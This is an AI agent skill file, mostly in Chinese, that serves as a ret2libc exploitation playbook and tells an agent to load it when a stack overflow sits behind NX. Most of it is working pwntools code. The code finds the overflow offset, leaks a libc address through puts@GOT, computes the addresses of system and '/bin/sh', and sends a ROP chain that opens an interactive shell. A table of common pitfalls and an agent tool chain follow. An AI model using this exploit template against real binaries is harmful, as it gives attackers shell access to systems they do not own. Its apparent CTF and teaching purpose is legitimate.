---
name: pwn-ret2libc
description: >-
  ret2libc attack playbook. Use when stack overflow with NX enabled and no system address. Covers libc leak via GOT, libc version identification, and ret2libc chain construction.
---

# SKILL: ret2libc — 栈溢出 + libc 泄露 + 控制流劫持

> **AI LOAD INSTRUCTION**: Use this skill when NX is enabled (no shellcode on stack) and you need to call system("/bin/sh"). Focus on leaking libc address via GOT table, identifying libc version, and constructing ret2libc ROP chain.

## 1. 前置检查

- `checksec` → NX enabled, No PIE (or PIE with leak), Partial RELRO
- 确认有栈溢出（输入长度 > 缓冲区大小）
- 确认无后门函数（`strings binary | grep -i shell`）

## 2. 攻击流程（三阶段）

### 阶段一：确定溢出偏移

```python
from pwn import *
# 方法1: cyclic
io = process('./binary')
io.sendline(cyclic(200))
# 观察崩溃地址，假设是 0x6261616b
offset = cyclic_find(0x6261616b)  # 得到偏移
```

### 阶段二：泄露 libc 地址

```python
# 找 pop_rdi gadget: ROPgadget --binary ./binary --only 'pop|ret'
# 构造 leak chain:
payload = b'A' * offset
payload += p64(pop_rdi)          # pop rdi; ret
payload += p64(elf.got['puts'])  # puts@got 地址
payload += p64(elf.plt['puts'])  # puts@plt 调用 puts
payload += p64(elf.symbols['main'])  # 返回 main 实现二次利用
io.sendline(payload)

# 接收泄露的地址
leaked = u64(io.recvline().strip().ljust(8, b'\x00'))
puts_real = leaked
```

### 阶段三：计算基址 + 构造 ret2libc

```python
# 查询 libc 版本（用 pwn_exploit libc_search 或 https://libc.rip）
# 假设确定 libc 版本后:
libc_base = puts_real - libc.symbols['puts']
system_addr = libc_base + libc.symbols['system']
bin_sh_addr = libc_base + next(libc.search(b'/bin/sh'))

# 注意: 64 位需要栈对齐，加一个 ret gadget
payload = b'A' * offset
payload += p64(ret_gadget)       # 栈对齐 (movaps 指令要求 16 字节对齐)
payload += p64(pop_rdi)
payload += p64(bin_sh_addr)
payload += p64(system_addr)
io.sendline(payload)
io.interactive()
```

## 3. 常见陷阱

| 问题 | 解决方案 |
|------|---------|
| system 执行直接 crash | 加 ret gadget 做栈对齐（16 字节） |
| 泄露地址不对 | 检查 `ljust(8, b'\x00')` 补齐 |
| libc 版本不对 | 用多个函数地址交叉验证（puts + printf + malloc） |
| PIE enabled | 先泄露程序基址（从栈上或格式化字符串） |
| Full RELRO | 不能改 GOT，但 ret2libc 仍可用 |

## 4. 工具链

```
binary_analysis (checksec) → binary_analysis (cyclic/offset) 
→ binary_analysis (ropgadget, --only 'pop|ret')
→ pwn_exploit (connect) → pwn_exploit (send leak payload) → pwn_exploit (recv)
→ pwn_exploit (libc_search) → pwn_exploit (send ret2libc payload)
```
